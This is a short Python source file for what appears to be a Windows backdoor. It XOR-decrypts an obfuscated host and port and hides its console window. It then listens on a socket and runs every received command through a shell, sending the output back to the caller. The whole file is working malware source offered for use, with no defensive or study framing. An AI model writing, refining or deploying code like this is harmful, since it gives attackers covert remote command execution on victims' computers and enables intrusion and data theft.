import socket
import subprocess 
import threading 
import base64
import ctypes
import os 
import sys

KEY = b"X" * 32 #KEY FOR XOR

ENCRYPTED_HOST = base64.b64decode("") #PUT THE BASE64 ENCODED STRING FROM encoder.py HERE
ENCRYPTED_PORT = base64.b64decode("") #PUT THE BASE64 ENCODED STRING FROM encoder.py HERE

# === FUNCTION TO DECRYPT THE XOR DATA ===
def xor_decrypt(data, key):
    return bytes(a^ b for a, b in zip(data, (key * (len(data) // len(key) + 1))[: len(data)]))

HOST = xor_decrypt (ENCRYPTED_HOST, KEY).decode() #DECRYPT HOST
PORT = int(xor_decrypt (ENCRYPTED_PORT, KEY).decode()) #DECRYPTO PORT

user32 = ctypes.windll.user32
kernel32 = ctypes.windll.kernel32
hwnd = kernel32.GetConsoleWindow()
if hwnd != 0:
    user32.ShowWindow(hwnd, 0)

def server():
    try:
        s = socket.socket()
        s.bind((HOST, PORT))
        s.listen(1)
        print(f"Server listening on {HOST}:{PORT}")
        while True:
            conn, addr = s.accept()
            print(f"Connected by {addr}")
            while True:
                cmd = conn.recv(1024).decode()
                if not cmd or cmd.lower() in ["exit", "quit"]:
                    break
                proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
                output = proc.stdout.read() + proc.stderr.read()
                conn.send(output + b"\n")
            conn.close()
    except Exception as e:
        print(f"Error: {e}")

threading.Thread(target=server, daemon=True).start()

while True:
    ctypes.windll.kernel32.Sleep(1000)
